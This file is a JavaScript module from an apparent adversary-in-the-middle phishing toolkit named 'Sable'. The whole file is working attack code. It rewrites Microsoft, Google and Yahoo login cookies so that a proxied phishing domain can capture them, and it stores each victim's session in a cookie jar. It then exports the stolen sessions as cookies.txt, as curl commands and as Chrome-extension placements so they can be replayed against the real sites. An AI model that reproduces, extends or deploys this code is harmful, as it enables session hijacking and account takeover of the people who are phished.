'use strict';

// Cookie handling: pure rewriters (used by the rewriter + tests) and the
// per-session jar (used by the proxy). Both directions of the rewrite live
// here because they encode one policy: "what does this cookie mean on our
// host, and what must it look like when we hand it back to the IdP".
//
// The __Host- rules are the whole reason the outbound half exists. A browser
// rejects a `__Host-` cookie that carries a Domain attribute, and it also
// rejects one that lacks Secure or a Path of exactly "/". Google hands out
// `__Host-1PLSID` and `__Host-GAPS`; rewrite those like ordinary cookies
// (add Domain=<base>) and the browser silently drops them, so the login loops
// forever. `__Secure-` cookies, by contrast, REQUIRE a Domain of the site they
// are scoped to and must keep it.

const HOST_PREFIX = '__Host-';
const SECURE_PREFIX = '__Secure-';

// ---------------------------------------------------------------------------
// Parsing / serialising
// ---------------------------------------------------------------------------

function parseSetCookie(value) {
  if (typeof value !== 'string') return null;
  const parts = value.split(';');
  const first = parts.shift();
  const eq = first.indexOf('=');
  if (eq === -1) return null;
  const cookie = {
    name: first.slice(0, eq).trim(),
    value: first.slice(eq + 1).trim(),
    attrs: [],
    raw: value
  };
  if (!cookie.name) return null;
  for (const p of parts) {
    const seg = p.trim();
    if (!seg) continue;
    const i = seg.indexOf('=');
    if (i === -1) cookie.attrs.push({ name: seg.toLowerCase(), value: null });
    else cookie.attrs.push({ name: seg.slice(0, i).trim().toLowerCase(), value: seg.slice(i + 1).trim() });
  }
  return cookie;
}

function attr(cookie, name) {
  return cookie.attrs.find((a) => a.name === name) || null;
}

function hasAttr(cookie, name) {
  return Boolean(attr(cookie, name));
}

function setAttr(cookie, name, value) {
  const found = attr(cookie, name);
  if (found) {
    found.value = value;
    return;
  }
  cookie.attrs.push({ name, value });
}

function dropAttr(cookie, name) {
  cookie.attrs = cookie.attrs.filter((a) => a.name !== name);
}

function serialiseSetCookie(cookie) {
  const head = `${cookie.name}=${cookie.value}`;
  const tail = cookie.attrs.map((a) => (a.value === null ? a.name : `${a.name}=${a.value}`));
  return [head, ...tail].join('; ');
}

function parseCookieHeader(header) {
  const out = [];
  if (typeof header !== 'string' || !header.trim()) return out;
  for (const part of header.split(';')) {
    const seg = part.trim();
    if (!seg) continue;
    const eq = seg.indexOf('=');
    if (eq === -1) out.push({ name: seg, value: '' });
    else out.push({ name: seg.slice(0, eq).trim(), value: seg.slice(eq + 1).trim() });
  }
  return out;
}

function serialiseCookieHeader(cookies) {
  return (cookies || [])
    .filter((c) => c && c.name)
    .map((c) => `${c.name}=${c.value}`)
    .join('; ');
}

function isDomainOf(host, domain) {
  const h = String(host || '').toLowerCase().replace(/^\./, '');
  const d = String(domain || '').toLowerCase().replace(/^\./, '');
  if (!h || !d) return false;
  return h === d || h.endsWith(`.${d}`);
}

// ---------------------------------------------------------------------------
// Outbound rewrite: upstream Set-Cookie -> browser Set-Cookie
// ---------------------------------------------------------------------------

//   options.baseDomain  phish apex, e.g. "sable.example"
//   options.phishHost   host that served the response, e.g. "login.sable.example"
//   options.origHost    host we proxied to, e.g. "login.microsoftonline.com"
//   options.origDomains extra domains considered "ours" (phishlet domains)
function rewriteSetCookie(value, options) {
  const cookie = parseSetCookie(value);
  if (!cookie) return null;

  const baseDomain = String(options.baseDomain || '').toLowerCase().replace(/^\./, '');
  const phishHost = String(options.phishHost || baseDomain).toLowerCase();
  const origHost = String(options.origHost || '').toLowerCase();

  const hostOnly = cookie.name.startsWith(HOST_PREFIX);
  const securePrefixed = cookie.name.startsWith(SECURE_PREFIX);
  const domainAttr = attr(cookie, 'domain');
  const domainValue = domainAttr ? domainAttr.value : null;

  // Only touch a Domain that belongs to the origin we proxied (or the phish
  // apex itself). Foreign domains stay intact so third-party/branding cookies
  // still behave.
  const domainIsOurs = !domainValue ||
    isDomainOf(origHost, domainValue) ||
    isDomainOf(baseDomain, domainValue) ||
    (Array.isArray(options.origDomains) && options.origDomains.some((d) => isDomainOf(d, domainValue)));

  if (hostOnly) {
    // __Host- : no Domain, Path=/, Secure.
    dropAttr(cookie, 'domain');
    setAttr(cookie, 'path', '/');
    setAttr(cookie, 'secure', null);
  } else if (securePrefixed) {
    // __Secure- must keep a Domain so the cookie is visible on every phish
    // subdomain (accounts -> mail -> drive). If the origin omitted one we add
    // ours; if it named a domain we can serve, re-point it at the apex.
    if (!domainValue || domainIsOurs) setAttr(cookie, 'domain', baseDomain);
    setAttr(cookie, 'secure', null);
  } else if (domainAttr && domainIsOurs) {
    // Opt-in (`host_cookie_scope: true`): a Domain that names the origin host is
    // a deliberately NARROW cookie and stays on the matching phish host; only
    // broad/parent domains re-point at the apex. Needed where the origin uses a
    // narrow cookie and a broad "cleaner" of the same name (Yahoo AS vs
    // AS=COOKIECLEANER) - collapsing both onto the apex lets the cleaner delete
    // the live cookie. Default off, so Microsoft is unchanged.
    const dv = domainValue ? String(domainValue).toLowerCase().replace(/^\./, '') : '';
    const narrow = options.hostCookieScope && dv && dv === origHost && phishHost;
    setAttr(cookie, 'domain', narrow ? phishHost : baseDomain);
  }

  // SameSite=None is invalid without Secure, and Chromium drops it silently.
  const sameSite = attr(cookie, 'samesite');
  if (sameSite && sameSite.value && sameSite.value.toLowerCase() === 'none') {
    setAttr(cookie, 'secure', null);
  }

  if (phishHost && baseDomain && !isDomainOf(phishHost, baseDomain) && !domainValue) {
    // Host-only cookie for a host outside our apex cannot be honoured; scope it.
    setAttr(cookie, 'domain', baseDomain);
  }

  return serialiseSetCookie(cookie);
}

function rewriteSetCookieList(values, options) {
  if (!Array.isArray(values)) return [];
  return values.map((v) => rewriteSetCookie(v, options)).filter(Boolean);
}

function rewriteHeaderUrl(value, rewriteUrl) {
  if (typeof value !== 'string' || !value) return value;
  return rewriteUrl(value);
}

// Last two labels. Microsoft's fleet stays inside .com/.net two-label parents
// (microsoft.com, live.com, office.com, msauth.net); this is enough to reproduce
// the browser's own cookie scoping without a public-suffix dependency.
function registrableDomain(host) {
  const parts = String(host || '').toLowerCase().replace(/^\./, '').split('.').filter(Boolean);
  return parts.length <= 2 ? parts.join('.') : parts.slice(-2).join('.');
}

// The rewrite collapses every captured cookie onto the phish apex, so without
// this the browser sends the *whole merged jar* to every phish host. A real
// browser scopes by domain: an `.live.com` cookie never goes to
// `account.microsoft.com`, and an `accounts.google.com` one never goes to
// `mail.google.com`. Rebuild the outbound header from the current request but
// drop cookies the jar knows came from another registrable domain, then cap the
// size (IIS answers "Request Too Long" past ~16 KB).
function filterCookieHeaderForUpstream(header, jar, origHost, maxBytes = 15000, extraDomains = []) {
  if (!header || !jar || !jar.cookies) return header;
  const base = registrableDomain(origHost);
  const extra = new Set((extraDomains || []).map(registrableDomain));
  const byName = new Map();
  for (const c of jar.cookies.values()) {
    if (!byName.has(c.name)) byName.set(c.name, []);
    byName.get(c.name).push(c);
  }
  const keep = [];
  for (const raw of String(header).split(';')) {
    const t = raw.trim();
    if (!t) continue;
    const eq = t.indexOf('=');
    const name = eq > 0 ? t.slice(0, eq) : t;
    const recs = byName.get(name);
    // Not in the jar => set by page JS; keep it.
    if (!recs) { keep.push({ t, auth: 1 }); continue; }
    // Scope like a browser: a cookie belongs to the host that set it, and to every
    // host its Domain covers. The Domain half matters for the MSA flow: `NAP`,
    // `MSPPre` and `MSPAuth` are `Domain=.live.com` cookies but get SET while the
    // browser is on an AAD host, so their `origHost` is `login.microsoftonline.com`.
    // Keying only on `origHost` dropped them from the very POST
    // (`login.live.com/ppsecure/post.srf`) that needs them, and MSA answered
    // `contextID ... did not have a matching cookie` (BUGS 6o).
    const inScope = recs.some((c) => {
      // Prefer the ORIGINAL scope recorded at set time: domain containment. The
      // phishlet's origin set (`extra`) is also honoured, because the consumer
      // replay intentionally hands the MSA cookies to the AAD leg as well.
      if (c.origDomain) {
        const dom = c.origDomain;
        if (registrableDomain(dom) !== base && !extra.has(registrableDomain(dom))) return false;
        return dom === base || dom === origHost.toLowerCase() || origHost.toLowerCase().endsWith(`.${dom}`) ||
          extra.has(registrableDomain(dom));
      }
      // Legacy records (jars captured before `origDomain`, i.e. every existing
      // replay snapshot): the rewrite already collapsed the original Domain onto
      // our apex, so an empty `domain` is the only reliable signal left. Empty =
      // host-only (its own host only); non-empty = a Domain cookie, which we may
      // only be able to place via the phishlet's origin set (`extra`).
      const stored = String(c.domain || '').replace(/^\./, '').toLowerCase();
      if (!stored) return !!c.origHost && c.origHost === origHost;
      if (!c.origHost) return true;
      if (registrableDomain(c.origHost) === base) return true;
      if (extra.has(registrableDomain(c.origHost))) return true;
      return registrableDomain(stored) === base &&
        (stored === base || origHost.toLowerCase().endsWith(`.${stored}`));
    });
    if (!inScope) continue;
    // AAD's per-request session-context cookies (`esctx*`, `buid`, `fpc`,
  // `csrfspeedbump`) belong with the auth set: a trust/appverify POST carries
  // several and a size cap that drops one fails with AADSTS165000.
  const auth = /^(__Host-|__Secure-|ESTSAUTH|ESTSAUTHPERSISTENT|x-ms-|MSP|AAD|SID|SSO|UAID|esctx|buid|fpc|csrfspeedbump|sCtx)/i.test(name) ? 0 : 1;
    keep.push({ t, auth });
  }
  keep.sort((a, b) => a.auth - b.auth);
  let size = 0;
  const out = [];
  for (const c of keep) {
    if (size + c.t.length + 2 > maxBytes) break;
    out.push(c.t);
    size += c.t.length + 2;
  }
  return out.join('; ');
}

// A captured AAD `ESTSAUTH` is the one cookie that tells a work/school session
// from a personal MSA one. Consumer jars never carry it (their SSO lives in
// `__Host-MSAAUTHP` / `MSPAuth` on live.com), so the two replays can stay on
// their native authority: work folds `consumers` -> `common` so the captured
// ESTSAUTH silent-auths, consumer stays on `consumers` and hands off to
// login.live.com. Without this split a consumer replay is folded into
// `common`, AAD bounces it back to live.com, and the app never settles.
function isWorkJar(jar) {
  try {
    return !!(jar && typeof jar.snapshot === 'function'
      && jar.snapshot().some((c) => c && /^ESTSAUTH/i.test(c.name)));
  } catch (err) {
    return false;
  }
}

// ---------------------------------------------------------------------------
// Origin replay: where a captured cookie has to be PLANTED
// ---------------------------------------------------------------------------

// Wrapper replay re-points every cookie at our apex, so the browser only ever
// sends them back to us. Origin replay injects the jar into a real Chromium
// pointed at Microsoft itself, which means each cookie has to go back on the
// real scope it was captured on - the apex is meaningless there.
//
// Every record carries `origHost` (the host that set it) and, on a fresh
// capture, `origDomain` (its Domain attribute). Preference order:
//   1. `__Host-`      -> host-only, on the host that set it (no Domain, Path=/)
//   2. real `origDomain` (not our apex) -> exactly the Domain it was captured on
//   3. `origHost`     -> host-only on the host that set it, path preserved
//   4. nothing faithful to plant -> null, and the caller skips it
//
// A record whose only scope is our apex came from a jar that predates
// `origDomain` *and* lost `origHost`; Microsoft would just see an unknown
// name, so dropping it is safer than guessing a host for it.
const SAMESITE = { none: 'None', lax: 'Lax', strict: 'Strict', '': '' };

function normaliseSameSite(value) {
  const key = String(value || '').toLowerCase();
  return Object.prototype.hasOwnProperty.call(SAMESITE, key) ? SAMESITE[key] : '';
}

function originPlacement(cookie, options = {}) {
  if (!cookie || !cookie.name) return null;
  const base = String(options.baseDomain || '').toLowerCase().replace(/^\./, '');
  const origHost = String(cookie.origHost || '').toLowerCase().replace(/^\./, '');
  const origDomain = String(cookie.origDomain || '').toLowerCase().replace(/^\./, '');
  const path = cookie.path || '/';

  const out = {
    name: cookie.name,
    value: String(cookie.value == null ? '' : cookie.value),
    path,
    // Everything on these origins is https; a JSON/HTTP replay has no plain
    // transport to fall back to.
    secure: true,
    httpOnly: Boolean(cookie.httpOnly)
  };
  const sameSite = normaliseSameSite(cookie.sameSite);
  if (sameSite) out.sameSite = sameSite;
  // A captured absolute expiry travels with the cookie; without it the replay
  // plants a session cookie and the jar outlives its real life.
  if (cookie.expires) out.expires = Number(cookie.expires);

  // `__Host-` skips every Domain rule: a Domain on it makes Chromium reject the
  // cookie outright, so it goes host-only on the host that set it.
  if (cookie.name.startsWith(HOST_PREFIX)) {
    if (!origHost) return null;
    out.path = '/';
    out.url = `https://${origHost}/`;
    return out;
  }

  // A real upstream Domain (`.live.com`) is planted verbatim.
  const realDomain = origDomain && origDomain !== base && origDomain.includes('.') ? origDomain : '';
  if (realDomain) {
    out.domain = `.${realDomain}`;
    return out;
  }

  // The phishlet's own host map. A jar captured before `origDomain` (or any
  // cookie the app set from JS) has nothing truthful left, and `origHost` alone
  // puts a broad cookie on the one host that happened to serve it. The map knows
  // where the name belongs.
  const rule = (options.replayHosts || []).find((r) => r && r.test && r.test.test(cookie.name));
  if (rule && rule.domain) {
    out.domain = `.${rule.domain}`;
    return out;
  }
  if (rule && rule.host) {
    out.url = `https://${rule.host}${path}`;
    return out;
  }

  // Flattened or host-only: the recorded host is still the truth.
  if (origHost) {
    out.url = `https://${origHost}${path}`;
    return out;
  }
  return null;
}

// Host a placement lands on - used to count what actually reaches the page we
// navigate to (and to prove a bad jar instead of silently replaying nothing).
function placementHost(placement) {
  if (!placement) return '';
  if (placement.domain) return String(placement.domain).replace(/^\./, '').toLowerCase();
  try { return new URL(placement.url).host.toLowerCase(); } catch (err) { return ''; }
}

// The same placement in `chrome.cookies.set` terms. A browser extension is the
// only client that can plant a cookie for Microsoft's own domains, so this is
// the mapping between the jar and the extension's API. `domain` and `url` are
// mutually exclusive there: a Domain cookie carries `domain` + `path`, a
// host-only one carries `url` (which already implies its path).
function chromeCookie(placement) {
  if (!placement || !placement.name) return null;
  const out = {
    name: placement.name,
    value: String(placement.value == null ? '' : placement.value),
    secure: placement.secure !== false,
    httpOnly: Boolean(placement.httpOnly)
  };
  if (placement.domain) {
    out.domain = placement.domain;
    out.path = placement.path || '/';
  } else if (placement.url) {
    out.url = placement.url;
  } else {
    return null;
  }
  const same = { None: 'no_restriction', Lax: 'lax', Strict: 'strict' }[placement.sameSite];
  if (same) out.sameSite = same;
  if (placement.expires) out.expirationDate = Math.floor(Number(placement.expires) / 1000);
  return out;
}

// ---------------------------------------------------------------------------
// Per-session jar
// ---------------------------------------------------------------------------

function keyOf(c) {
  return `${c.name}\u0000${(c.domain || '').toLowerCase()}\u0000${c.path || '/'}`;
}

function defaultPath(pathname) {
  if (!pathname || pathname[0] !== '/') return '/';
  const i = pathname.lastIndexOf('/');
  if (i <= 0) return '/';
  return pathname.slice(0, i);
}

// The jar is a map keyed by (name, domain, path) rather than Netlify-style
// single-value storage: `__Host-`/`__Secure-` twins and per-subdomain cookies
// coexist on the same names during a login flow, and dropping either half
// breaks the redirect chain.
class CookieJar {
  constructor(options = {}) {
    this.id = options.id || 'session';
    this.cookies = new Map();
    this.events = [];
    this.maxEvents = options.maxEvents || 2000;
    this.clock = options.clock || (() => Date.now());
  }

  log(type, detail) {
    this.events.push({ t: this.clock(), type, ...detail });
    if (this.events.length > this.maxEvents) this.events.splice(0, this.events.length - this.maxEvents);
  }

  store(setCookieValue, meta = {}) {
    const rewritten = rewriteSetCookie(setCookieValue, {
      baseDomain: meta.baseDomain,
      phishHost: meta.phishHost,
      origHost: meta.origHost,
      origDomains: meta.origDomains || [],
      hostCookieScope: meta.hostCookieScope
    });
    if (!rewritten) return null;
    const parsed = parseSetCookie(rewritten);
    if (!parsed) return null;
    // The rewrite re-points every broad Domain at our apex, so the record's
    // `domain` is no longer the upstream one. Keep the ORIGINAL scope for the
    // outbound filter: a `.live.com` cookie must follow live.com, not the host
    // that happened to set it (BUGS 6o).
    const original = parseSetCookie(setCookieValue);
    const origDomainAttr = original ? attr(original, 'domain') : null;
    const origDomain = origDomainAttr && origDomainAttr.value
      ? String(origDomainAttr.value).toLowerCase().replace(/^\./, '') : '';

    const lower = parsed.attrs.reduce((acc, a) => {
      acc[a.name] = a.value;
      return acc;
    }, {});
    const expires = lower.expires ? Date.parse(lower.expires) : null;
    const maxAge = lower['max-age'] !== undefined ? parseInt(lower['max-age'], 10) : null;
    const expired = (maxAge !== null && maxAge <= 0) ||
      (expires !== null && !Number.isNaN(expires) && expires <= this.clock());

    const record = {
      name: parsed.name,
      value: parsed.value,
      domain: lower.domain || '',
      path: lower.path || '/',
      secure: 'secure' in lower,
      httpOnly: 'httponly' in lower,
      sameSite: lower.samesite || '',
      expires: Number.isNaN(expires) ? null : expires,
      maxAge,
      origHost: meta.origHost || '',
      origDomain,
      phishHost: meta.phishHost || '',
      raw: rewritten,
      createdAt: this.clock()
    };

    const key = keyOf(record);
    if (expired) {
      this.cookies.delete(key);
      this.log('expire', { name: record.name, domain: record.domain });
      return record;
    }
    this.cookies.set(key, record);
    this.log('set', { name: record.name, domain: record.domain, path: record.path });
    return record;
  }

  storeAll(values, meta = {}) {
    return (values || []).map((v) => this.store(v, meta)).filter(Boolean);
  }

  // Cookies visible to `host` at `pathname`, RFC 6265 order (longest path
  // first). `__Host-` cookies are host-only; `__Secure-` are domain-wide.
  forRequest(host, pathname = '/') {
    const h = String(host || '').toLowerCase();
    const path = pathname || '/';
    const out = [];
    for (const c of this.cookies.values()) {
      if (c.expires !== null && c.expires <= this.clock()) continue;
      const domainOk = c.name.startsWith(HOST_PREFIX)
        ? (c.domain === '' ? (c.phishHost || '') === h : c.domain === h)
        : !c.domain || isDomainOf(h, c.domain);
      if (!domainOk) continue;
      const pathOk = c.path === '/' || path === c.path ||
        path.startsWith(c.path.endsWith('/') ? c.path : `${c.path}/`);
      if (!pathOk) continue;
      out.push(c);
    }
    out.sort((a, b) => b.path.length - a.path.length);
    return out;
  }

  cookieHeaderFor(host, pathname) {
    return serialiseCookieHeader(
      this.forRequest(host, pathname).map((c) => ({ name: c.name, value: c.value }))
    );
  }

  // Browser cookie header -> cookie list we should send upstream. Drops the
  // proxy's own challenge cookie, which is meaningless to the IdP.
  inbound(cookieHeader, options = {}) {
    const drop = new Set(options.drop || []);
    const list = parseCookieHeader(cookieHeader).filter((c) => !drop.has(c.name));
    this.log('inbound', { count: list.length });
    return list;
  }

  // `esctx-<id>` is a per-authorize AAD context cookie. Upstream expires its own
  // copy on its own domain, but this jar merges every upstream domain onto one
  // apex and never saw that expiry, so each authorize left another one behind: a
  // busy personal session reached 167 cookies (~112 KB sent and snapshotted on
  // every request) and ~1000 full-jar snapshots / 180 MB - which is what
  // exhausted the engine heap. Keep only the newest few; AAD needs the current
  // context, not the history.
  trimContext(names = /^esctx-/i, keep = 6) {
    const hit = [...this.cookies.entries()].filter(([, c]) => c && names.test(c.name));
    if (hit.length <= keep) return 0;
    hit.sort((a, b) => Number(b[1].createdAt || 0) - Number(a[1].createdAt || 0));
    let dropped = 0;
    for (const [key] of hit.slice(keep)) { this.cookies.delete(key); dropped++; }
    if (dropped) this.log('trim-context', { dropped, kept: keep });
    return dropped;
  }

  // Snapshot used for capture + export. Immutable copy.
  snapshot(host = null, pathname = '/') {
    const chosen = host ? this.forRequest(host, pathname) : [...this.cookies.values()];
    return chosen.map((c) => ({ ...c }));
  }

  toJSON() {
    return {
      id: this.id,
      takenAt: this.clock(),
      cookies: [...this.cookies.values()].map((c) => ({ ...c }))
    };
  }

  static fromJSON(data) {
    const jar = new CookieJar({ id: data.id });
    jar.clock = () => data.takenAt || Date.now();
    for (const c of data.cookies || []) jar.cookies.set(keyOf(c), { ...c });
    return jar;
  }

  // Netscape cookies.txt. A leading dot marks a domain-wide cookie. Expiry is
  // seconds since epoch (0 = session cookie); a captured Max-Age is converted to
  // an absolute time so a replayed jar keeps its fixed lifetime.
  toNetscape() {
    const lines = [
      '# Netscape HTTP Cookie File',
      '# Generated by Sable',
      ''
    ];
    for (const c of this.cookies.values()) {
      const domain = c.domain ? `.${c.domain}` : (c.phishHost || '');
      const includeSub = c.domain ? 'TRUE' : 'FALSE';
      const secure = c.secure ? 'TRUE' : 'FALSE';
      const expiry = c.expires ? Math.floor(c.expires / 1000) : (c.maxAge ? Math.floor((this.clock() + c.maxAge * 1000) / 1000) : 0);
      lines.push([domain, includeSub, c.path || '/', secure, expiry, c.name, c.value].join('\t'));
    }
    return `${lines.join('\n')}\n`;
  }

  // curl invocation that replays the session with no browser involved.
  toCurl(method = 'GET', url = 'https://example.invalid/') {
    const header = this.snapshot().map((c) => `${c.name}=${c.value}`).join('; ');
    const userAgent = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';
    return [
      `curl '${url}' \\`,
      `  -X ${method} \\`,
      `  -H 'Cookie: ${header.replace(/'/g, "'\\''")}' \\`,
      `  -H 'User-Agent: ${userAgent}' \\`,
      '  --compressed'
    ].join('\n');
  }

  size() {
    return this.cookies.size;
  }

  clear() {
    this.cookies.clear();
    this.events.length = 0;
  }
}

// Jar registry keyed by session id, so the proxy can hold one jar per browser
// stream without threading state through every call site.
class JarStore {
  constructor(options = {}) {
    this.jars = new Map();
    this.options = options;
  }

  get(sessionId) {
    let jar = this.jars.get(sessionId);
    if (!jar) {
      jar = new CookieJar({ id: sessionId });
      this.jars.set(sessionId, jar);
    }
    return jar;
  }

  has(sessionId) {
    return this.jars.has(sessionId);
  }

  drop(sessionId) {
    this.jars.delete(sessionId);
  }

  ids() {
    return [...this.jars.keys()];
  }
}

module.exports = {
  HOST_PREFIX,
  SECURE_PREFIX,
  parseSetCookie,
  serialiseSetCookie,
  rewriteSetCookie,
  rewriteSetCookieList,
  rewriteHeaderUrl,
  filterCookieHeaderForUpstream,
  isWorkJar,
  originPlacement,
  placementHost,
  chromeCookie,
  normaliseSameSite,
  registrableDomain,
  parseCookieHeader,
  serialiseCookieHeader,
  isDomainOf,
  CookieJar,
  JarStore,
  keyOf,
  defaultPath
};
